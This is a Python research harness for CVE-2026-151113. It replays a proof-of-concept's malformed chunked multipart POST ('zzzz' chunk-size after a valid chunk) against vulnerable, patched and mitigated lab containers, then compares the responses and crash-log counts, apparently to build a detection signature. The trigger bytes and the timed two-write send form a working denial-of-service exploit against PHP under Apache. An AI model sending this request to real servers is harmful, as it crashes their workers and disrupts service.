#!/usr/bin/env python3
"""CVE-2026-151113 - send the exploit's request to each arm and record what each one did.

    ./poc.py                      # every arm in .env, write probes/<role>.json per arm
    ./poc.py --arm vuln           # one arm
    ./poc.py --trials 5           # repeat the trigger rows (the reference PoC defaults to 3)

WHY THIS HARNESS WRITES SO Instead OF USING curl.
The trigger is not a request curl can express. GHSA-6mvj-rw88-vq2q's trigger is a `POST` whose
`Transfer-Encoding: chunked` body stops being well-formed halfway through: one valid chunk, then a
chunk-size line that is not hex (`zzzz`). curl always frames a body it is given with a correct framing,
so the reference PoC (lab/php-151113/ref/1dayexploit-exploit.py) opens a raw socket, writes the
headers plus the valid chunk, sleeps, and writes the invalid chunk - and then decides between
`clean400` (a patched server's deferred ErrorDocument answer), `crash` (empty reply / connection reset
/ hang, the worker died) and `other`. This file keeps that three-way verdict exactly, because it is the
signal, and adds the two things a signature needs and a one-shot exploit script does not:

  * the response's own headers, so a 400 can be attributed. `HTTP/1.1 400` from the patched arm carries
    `X-Lab-Route: /err.php` (the PHP error document answered, which is what the fix changed) while the
    same status from the mit arm carries `Server: Apache/...` and no X-Lab-* headers (Apache's built-in
    page). The reference cannot tell those apart - it looks only at the status line - and the whole
    point of the third arm is that difference;
  * the victim's own crash ledger, counted before and after every batch. `X-Powered-By` and the
    response body cannot name the cause of a missing answer, and the container's
    `zend_mm_heap corrupted` + `AH00052: child pid N exit signal Abort (6)` lines can (the same reason
    lab/php-151055 counts `AH00052` lines; note the signal here is `Abort (6)`, from Zend MM's own
    abort, not the `Segmentation fault (11)` that lane grepped for - a counter that only matches
    "Segmentation fault" reads this crash as "no crash").

WHAT THE PROBE TABLE IS
The rows are the entry's fixture set and the A/B's probe set, from one place: every request the entry
claims is sent to every arm, plus the rows that must NOT be claimed (a plain GET, a POST with a
Content-Length, a chunked POST with no Content-Type). One socket per row, so no row is answered from a
keep-alive connection's leftover bytes (lab/php-128988's harness lost 16 of 18 rows that way).

Writes happen per arm, not per run: a run that buffered everything and died mid-way left nothing on disk
while `check` and `--check-sync` kept reading the stale measured.json (lab/php-150739).
"""

from __future__ import annotations

import argparse
import datetime
import hashlib
import json
import os
import re
import socket
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
CVE = "CVE-2026-151113"
LAB_APP = "php-151113"

# The exact bytes the reference PoC puts on the wire (ref/1dayexploit-exploit.py:_build_trigger).
# Kept as one constant so the request the entry describes and the request that was measured cannot
# drift apart, the way lab/php-151070 keeps its payload table in probes/measured.json.
BOUNDARY = "X"
PART = '--{0}\r\nContent-Disposition: form-data; name="f"\r\n\r\nAAAA'.format(BOUNDARY)
VALID_CHUNK = "{0:x}\r\n{1}\r\n".format(len(PART), PART)          # 1d\r\n<part>\r\n
BAD_CHUNK_SIZE = "zzzz\r\n"                                        # not hex: Apache's 400 trigger
TERMINATOR = "0\r\n\r\n"                                           # a well-formed chunked body's end


def env_value(key: str) -> str:
    path = os.path.join(HERE, ".env")
    for line in open(path):
        raw = line.rstrip("\n")
        if raw.startswith("#") or "=" not in raw:
            continue
        if raw.split("=", 1)[0].strip() == key:
            return raw.split("=", 1)[0:2][1].split("#", 1)[0].strip().strip("'\"")
    raise SystemExit(f"{path} has no {key}")


ARMS = ("vuln", "patched", "mit")


def arm_target(role: str) -> dict:
    """host/port/container for a role, read from .env (the lane's only address table)."""
    row = {"vuln": ("vuln_container", "vuln_port"),
           "patched": ("patched_container", "patched_port"),
           "mit": ("mit_container", "mit_port")}[role]
    return {"role": role, "host": env_value("host"), "port": int(env_value(row[1])),
            "container": env_value(row[0])}


# --------------------------------------------------------------------------- the requests themselves

def _describe(data: bytes, started: float, verdict: str, error: str = "") -> dict:
    """Describe whatever bytes came back, in the one shape every caller and every run file expects.

    A partial read still contains a status line and headers, and the first version of this function only
    parsed them on the path that reached EOF: a peer that answers and keeps the connection open - which is
    what a gateway and an Apache worker both do with HTTP/1.1 keep-alive - came back as `status 0`, no
    headers, so the gateway A/B classified a proxied 200 as a crash (`no-answer:answered-partial`) and 8
    of 14 rows in the 2026-12-19T2110Z run were scored wrong. Every exit path now goes through here.
    """
    out = {"status": 0, "status_line": "", "headers": {}, "body": "", "body_sha256": "",
           "rtt_ms": round((time.time() - started) * 1000, 1), "verdict": verdict,
           "error": error, "raw_head": raw_head(data)}
    if not data:
        return out
    head, _, body = data.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    out["status_line"] = lines[0].decode("latin-1", "replace")
    match = re.match(r"HTTP/\d(?:\.\d)?\s+(\d{3})", out["status_line"])
    if match:
        out["status"] = int(match.group(1))
    for line in lines[1:]:
        name, sep, value = line.decode("latin-1", "replace").partition(":")
        if sep:
            out["headers"][name.strip().lower()] = value.strip()
    out["body"] = body.decode("latin-1", "replace")
    out["body_sha256"] = hashlib.sha256(body).hexdigest()
    if out["status"] and verdict == "empty-reply":
        out["verdict"] = "answered"
    return out


def _framing_complete(data: bytes) -> bool:
    """Has the whole response arrived? Answer it from the framing rather than from EOF.

    The A/B cannot afford to wait out the socket timeout on every row (14 rows x 2 arms x 10 s), and a
    keep-alive peer never closes the connection after a Content-Length response.
    """
    head, sep, body = data.partition(b"\r\n\r\n")
    if not sep:
        return False
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        name, colon, value = line.decode("latin-1", "replace").partition(":")
        if colon:
            headers[name.strip().lower()] = value.strip().lower()
    if "transfer-encoding" in headers and "chunked" in headers["transfer-encoding"]:
        return body.endswith(b"0\r\n\r\n")
    if headers.get("content-length", "").isdigit():
        return len(body) >= int(headers["content-length"])
    return False


def request_raw(host: str, port: int, request_bytes: bytes, timeout: float,
                source_address: str | None = None) -> dict:
    """Send exact bytes, read the reply, and describe it the way the reference PoC does.

    `source_address` exists for the gateway A/B: quarantine is keyed on the source, so a gateway that
    has classified 127.0.0.1 answers every later request from its memo (lab/php-128988 lost 16 of 18
    rows that way). Against a bare victim it is left unset.

    Returns a dict with `status` (int or 0), `status_line`, `headers`, `body`, `body_sha256`,
    `rtt_ms`, `raw_head` and `verdict` in:

      answered    a status line came back (also used for a partial read: the status is still parsed)
      answered-partial  bytes arrived but the framing never completed (recv timed out or reset)
      empty-reply the peer closed the connection without sending anything  (ref: "crash")
      reset       connection reset / broken pipe before any byte           (ref: "crash")

    `http.client` is not usable here on purpose: it adds headers (and for a body it always frames the
    body correctly), which is exactly what the trigger must not be.
    """
    started = time.time()
    try:
        sock = socket.create_connection((host, port), timeout=timeout,
                                        source_address=(source_address, 0) if source_address else None)
    except OSError as error:
        return {"status": 0, "status_line": "", "headers": {}, "body": "", "body_sha256": "",
                "rtt_ms": round((time.time() - started) * 1000, 1), "raw_head": "",
                "verdict": "reset", "error": f"connect: {error.__class__.__name__}: {error}"}
    data = b""
    timed_out = False
    try:
        sock.settimeout(timeout)
        sock.sendall(request_bytes)
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                timed_out = True
                break
            if not chunk:
                break
            data += chunk
            # Read until the framing is satisfied, with a byte ceiling for a 501/400 that keeps open.
            if _framing_complete(data) or len(data) > 65536:
                break
    except (ConnectionResetError, BrokenPipeError) as error:
        return _describe(data, started, "answered-partial" if data else "reset",
                         error.__class__.__name__)
    finally:
        try:
            sock.close()
        except OSError:
            pass
    if not data:
        return _describe(b"", started, "timeout" if timed_out else "empty-reply",
                         "recv timed out" if timed_out else "connection closed with no bytes")
    if timed_out:
        return _describe(data, started, "answered-partial", "recv timed out")
    return _describe(data, started, "answered")


def raw_head(data: bytes, limit: int = 400) -> str:
    """The first bytes of a partial reply, printable - enough to name a response without the body."""
    return data[:limit].decode("latin-1", "replace").replace("\r", "")


def forge(method: str, path: str, headers: list, body: str = "") -> bytes:
    """Exactly the bytes that go on the wire: request line, the headers given, CRLF, then `body`."""
    lines = [f"{method} {path} HTTP/1.1"] + [f"{name}: {value}" for name, value in headers]
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + body.encode("latin-1")


def build_probes(path: str) -> list:
    """(probe_id, request_bytes, claimed_by_entry, note) for one route.

    `claimed_by_entry` is computed from the rule the store declares - POST with a Content-Type and no
    Content-Length, or a body carrying the multipart marker - so the A/B can score a row as
    "declared claimed and answered inline" instead of trusting a remembered list.
    """
    shape_needing_length = ("Content-Length", "0")
    probes = []

    # 1. GET <path> - answered by index.php, never claimed by this entry.
    probes.append((
        f"get{path}",
        forge("GET", path, [("Host", "{0}"), ("Accept", "*/*")]),
        False,
        "the benign control row: a plain GET is not this entry's shape",
    ))
    # 2. POST <path> with Content-Length and a urlencoded body - a POST, but not chunked: the
    #    negative half of the content_length_in: ["-"] predicate.
    body = "a=1&b=2"
    probes.append((
        f"post_content_length{path}",
        forge("POST", path, [("Host", "{0}"), ("Content-Type", "application/x-www-form-urlencoded"),
                             ("Content-Length", str(len(body)))], body),
        False,
        "POST with a Content-Length: not the entry's shape (content_length_in is [\"-\"])",
    ))
    # 3. POST <path>, chunked, no Content-Type - the other half of the negative pair: a chunked body
    #    with no Content-Type is not what the advisory's multipart parser engages on.
    probes.append((
        f"post_chunked_no_content_type{path}",
        forge("POST", path, [("Host", "{0}"), ("Transfer-Encoding", "chunked")],
              VALID_CHUNK + TERMINATOR),
        False,
        "chunked POST without Content-Type: not the entry's shape",
    ))
    # 4. POST <path>, chunked, multipart, well framed - the entry's shape with a *valid* body. The
    #    entry claims it, every arm answers it, and the victim reports the framing it received.
    probes.append((
        f"post_chunked_multipart{path}",
        forge("POST", path, [("Host", "{0}"), ("Transfer-Encoding", "chunked"),
                             ("Content-Type", f"multipart/form-data; boundary={BOUNDARY}")],
              VALID_CHUNK + TERMINATOR),
        True,
        "the entry's shape with a well-formed body: claimed on every arm, answered by index.php",
    ))
    # 5. POST <path>, chunked, multipart, with the body marker but no valid framing at all (a single
    #    bad chunk-size line). This is the request that kills a vulnerable worker.
    probes.append((
        f"post_malformed_framing{path}",
        forge("POST", path, [("Host", "{0}"), ("Transfer-Encoding", "chunked"),
                             ("Content-Type", f"multipart/form-data; boundary={BOUNDARY}")],
              BAD_CHUNK_SIZE),
        True,
        "the exploit request: malformed chunk-size after the headers - vuln dies, patched and mit 400",
    ))
    # 6. POST <path>, chunked, multipart, body sent as the reference sends it: valid chunk written
    #    first, then the invalid chunk-size. Through a socket this is two writes, so the harness
    #    handles it separately (send_trigger) and this row exists for the A/B's probe table.
    probes.append((
        f"post_valid_then_bad_chunk{path}",
        forge("POST", path, [("Host", "{0}"), ("Transfer-Encoding", "chunked"),
                             ("Content-Type", f"multipart/form-data; boundary={BOUNDARY}")],
              VALID_CHUNK + BAD_CHUNK_SIZE),
        True,
        "the reference PoC's exact bytes: one valid chunk, then `zzzz\\r\\n`",
    ))
    _ = shape_needing_length
    return probes


def send_trigger(host: str, port: int, path: str, timeout: float, pause: float = 0.3,
                 source_address: str | None = None) -> dict:
    """The reference PoC's own send pattern: headers + valid chunk, pause, then the bad chunk-size.

    The pause matters. The vulnerable path needs Apache to have handed the body to PHP's rfc1867 parser
    before the invalid chunk arrives; writing all bytes at once lets Apache reject the framing before
    PHP is parked in the parser, which is a different (and non-crashing) code path. ref/...exploit.py
    uses 0.3 s between the two writes and 0.5 s before reading; both are kept.
    """
    head = forge("POST", path, [("Host", host), ("Transfer-Encoding", "chunked"),
                                ("Content-Type", f"multipart/form-data; boundary={BOUNDARY}")],
                 VALID_CHUNK)
    started = time.time()
    try:
        sock = socket.create_connection((host, port), timeout=timeout,
                                        source_address=(source_address, 0) if source_address else None)
    except OSError as error:
        return {"verdict": "other", "error": f"connect: {error.__class__.__name__}: {error}",
                "rtt_ms": round((time.time() - started) * 1000, 1), "status": 0, "headers": {},
                "body_sha256": "", "status_line": ""}
    data = b""
    try:
        sock.settimeout(timeout)
        sock.sendall(head)
        time.sleep(pause)
        sock.sendall(BAD_CHUNK_SIZE.encode("latin-1"))
        time.sleep(pause + 0.2)
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(data) > 65536:
                    break
        except socket.timeout:
            return {"verdict": "crash", "error": "no response (recv timed out)",
                    "rtt_ms": round((time.time() - started) * 1000, 1), "status": 0, "headers": {},
                    "body_sha256": "", "status_line": "", "raw_head": raw_head(data)}
        except (ConnectionResetError, BrokenPipeError) as error:
            return {"verdict": "crash", "error": f"connection reset mid-request ({error.__class__.__name__})",
                    "rtt_ms": round((time.time() - started) * 1000, 1), "status": 0, "headers": {},
                    "body_sha256": "", "status_line": "", "raw_head": raw_head(data)}
    finally:
        try:
            sock.close()
        except OSError:
            pass
    rtt = round((time.time() - started) * 1000, 1)
    if not data:
        return {"verdict": "crash", "error": "empty reply (worker died before answering)",
                "rtt_ms": rtt, "status": 0, "headers": {}, "body_sha256": "", "status_line": ""}
    head_bytes, _, body = data.partition(b"\r\n\r\n")
    lines = head_bytes.split(b"\r\n")
    status_line = lines[0].decode("latin-1", "replace")
    headers = {}
    for line in lines[1:]:
        name, sep, value = line.decode("latin-1", "replace").partition(":")
        if sep:
            headers[name.strip().lower()] = value.strip()
    status = 0
    match = re.match(r"HTTP/\d(?:\.\d)?\s+(\d{3})", status_line)
    if match:
        status = int(match.group(1))
    if status == 400:
        verdict = "clean400"
    else:
        verdict = "other"
    return {"verdict": verdict, "error": "", "rtt_ms": rtt, "status": status,
            "status_line": status_line, "headers": headers,
            "body": body.decode("latin-1", "replace"),
            "body_sha256": hashlib.sha256(body).hexdigest()}


# ------------------------------------------------------------------ the victim's own crash ledger

CRASH_PATTERNS = {
    # The reference names the mechanism as `zend_mm_heap corrupted` -> abort. lab/php-151055's harness
    # counted only `exit signal Segmentation fault`; on this CVE the child exits `Abort (6)`, so both
    # spellings are counted and each is reported separately.
    "zend_mm_heap_corrupted": r"zend_mm_heap corrupted",
    "child_exit_abort": r"AH00052: child pid \d+ exit signal Abort \(6\)",
    "child_exit_segfault": r"AH00052: child pid \d+ exit signal Segmentation fault \(11\)",
    "child_exit_any": r"AH00052: child pid \d+ exit signal",
}


def crash_ledger(arm: dict) -> dict:
    """Count the container's own death notices, per pattern, from `podman logs`.

    Read with `sudo -n podman logs --tail`, never by tailing /var/log/apache2/access.log inside the
    container: in the php:*-apache images those paths are symlinks to /dev/stdout and `tail` on them
    never returns (lab/php-150739 lost twenty minutes to that).
    """
    ssh = ["ssh", "-n", "-o", "StrictHostKeyChecking=no", "-o", "ConnectTimeout=10", arm["host"]]
    try:
        log = subprocess.run(ssh + [f"sudo -n podman logs --tail 4000 {arm['container']} 2>&1"],
                             capture_output=True, text=True, timeout=60).stdout
    except (subprocess.TimeoutExpired, OSError) as error:
        return {"error": str(error)}
    counts = {name: len(re.findall(pattern, log)) for name, pattern in CRASH_PATTERNS.items()}
    counts["log_bytes"] = len(log)
    return counts


# ------------------------------------------------------------------------- what each arm must answer

def expected_for(role: str, probe_id: str) -> str:
    """What this arm must answer to this probe, stated per arm rather than as one expectation.

    The reference PoC's differential is the source of the vuln/patched pair; the mit row is this
    lane's addition (the advisory's workaround), and it is the row that shows the 400 comes from the
    error document rather than from the version.
    """
    if "malformed" in probe_id or "valid_then_bad" in probe_id:
        return {"vuln": "no answer (the worker dies mid-request; the container logs the abort)",
                "patched": "400 whose body is /err.php - the deferred ErrorDocument the fix ships",
                "mit": "400 whose body is Apache's static page - no PHP ran, so no X-Lab-* headers"}[role]
    if probe_id.startswith("get"):
        return "200 from index.php (the arm is alive)"
    if "chunked_multipart" in probe_id:
        return "200 from index.php, and X-Lab-Transfer-Encoding: chunked proves the framing survived"
    return "200 from index.php"


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=f"{CVE} victim harness")
    parser.add_argument("--arm", default="all", choices=("all",) + ARMS)
    parser.add_argument("--trials", type=int, default=3,
                        help="repeat the exploit-request rows this many times per arm (ref default: 3)")
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--out", default=os.path.join(HERE, "probes"))
    args = parser.parse_args(argv)

    os.makedirs(os.path.join(args.out, "bodies"), exist_ok=True)
    arms = ARMS if args.arm == "all" else (args.arm,)
    started = datetime.datetime.now(datetime.timezone.utc)
    measured = {"cve": CVE, "app": LAB_APP, "started": started.isoformat(timespec="seconds"),
                "trials": args.trials, "routes": ["/index.php", "/err.php"], "arms": {}}
    for role in arms:
        arm = arm_target(role)
        facts_path = os.path.join(HERE, "probes", "facts", f"{role}.json")
        arm["facts"] = json.load(open(facts_path)) if os.path.isfile(facts_path) else {}
        before = crash_ledger(arm)
        rows = []
        for path in ("/index.php", "/err.php"):
            for probe_id, request_bytes, claimed, note in build_probes(path):
                for trial in range(1, args.trials + 1) if "malformed" in probe_id else (1,):
                    request = request_bytes.replace(b"{0}", arm["host"].encode())
                    if "valid_then_bad" in probe_id:
                        # the reference's two-write pattern, not one buffer
                        result = send_trigger(arm["host"], arm["port"], path, args.timeout)
                    else:
                        result = request_raw(arm["host"], arm["port"], request, args.timeout)
                    row = {"probe": probe_id, "arm": role, "trial": trial,
                           "method": request.split(b" ", 1)[0].decode("latin-1"),
                           "request": path, "claimed_by_entry": claimed,
                           "expected": expected_for(role, probe_id), "note": note,
                           "request_bytes_sha256": hashlib.sha256(request).hexdigest(),
                           "request_len": len(request)}
                    row.update({k: v for k, v in result.items() if k not in ("body",)})
                    rel = os.path.join(args.out, "bodies", role, f"{probe_id}_t{trial}.txt")
                    os.makedirs(os.path.dirname(rel), exist_ok=True)
                    with open(rel, "w") as handle:
                        handle.write(result.get("body") or result.get("raw_head") or "")
                    rows.append(row)
        after = crash_ledger(arm)
        record = {"arm": role, "container": arm["container"], "port": arm["port"],
                  "php_version": arm["facts"].get("php_version"),
                  "server_version": arm["facts"].get("server_version"),
                  "error_document": arm["facts"].get("error_document"),
                  "crash_ledger_before": before, "crash_ledger_after": after,
                  "rows": rows}
        measured["arms"][role] = record
        with open(os.path.join(args.out, f"{role}.json"), "w") as handle:
            json.dump(record, handle, indent=2)
            handle.write("\n")
        # written per arm so an interrupted run still leaves this arm's answer behind
        with open(os.path.join(args.out, "measured.json"), "w") as handle:
            json.dump(measured, handle, indent=2)
            handle.write("\n")
        lines = [f"# {CVE} {role} :{arm['port']} php {record['php_version']} "
                 f"({record['server_version']}), ErrorDocument 400 {record['error_document']}",
                 f"# crash ledger before: {before}", f"# crash ledger after:  {after}"]
        for row in rows:
            lines.append(f"# {row['probe']:44s} t{row['trial']} -> {row.get('status') or '-':>3} "
                         f"{row.get('verdict'):14s} {row.get('status_line', '')[:48]}")
        with open(os.path.join(args.out, f"summary-{role}.txt"), "w") as handle:
            handle.write("\n".join(lines) + "\n")

    with open(os.path.join(args.out, "summary.txt"), "w") as handle:
        handle.write(f"# {CVE} measurement {started.isoformat(timespec='seconds')}Z\n")
        for role in arms:
            handle.write(open(os.path.join(args.out, f"summary-{role}.txt")).read())
    print(f"wrote {os.path.join(args.out, 'measured.json')} for {', '.join(arms)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
